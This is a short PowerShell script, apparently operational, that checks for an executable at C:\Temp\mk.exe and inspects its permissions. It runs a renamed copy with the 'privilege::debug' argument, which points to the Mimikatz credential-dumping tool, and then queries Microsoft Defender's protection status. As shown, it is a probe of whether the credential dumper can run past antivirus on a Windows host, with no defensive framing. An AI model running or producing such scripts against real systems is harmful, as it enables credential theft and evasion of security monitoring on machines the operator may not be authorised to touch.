$ErrorActionPreference='Continue'
"XP=" + (Test-Path C:\Temp\mk.exe)
if(Test-Path C:\Temp\mk.exe){ $i=Get-Item C:\Temp\mk.exe; "SZ=" + $i.Length + " ATTR=" + $i.Attributes; (Get-Acl C:\Temp\mk.exe).Access | % { "$($_.IdentityReference) $($_.FileSystemRights) $($_.AccessControlType)" } | Select -First 6 }
Copy-Item C:\Temp\mk.exe C:\Temp\mk2.exe -Force -EA 0
try { $o = & C:\Temp\mk2.exe "privilege::debug" "exit" 2>&1 | Out-String; "MK2 LEN=" + $o.Length + " RC=" + $LASTEXITCODE } catch { "MK2 EX $($_.Exception.Message)" }
"=== MP"; (Get-MpComputerStatus | Select AMRunningMode,RealTimeProtectionEnabled,AntivirusEnabled | Out-String)
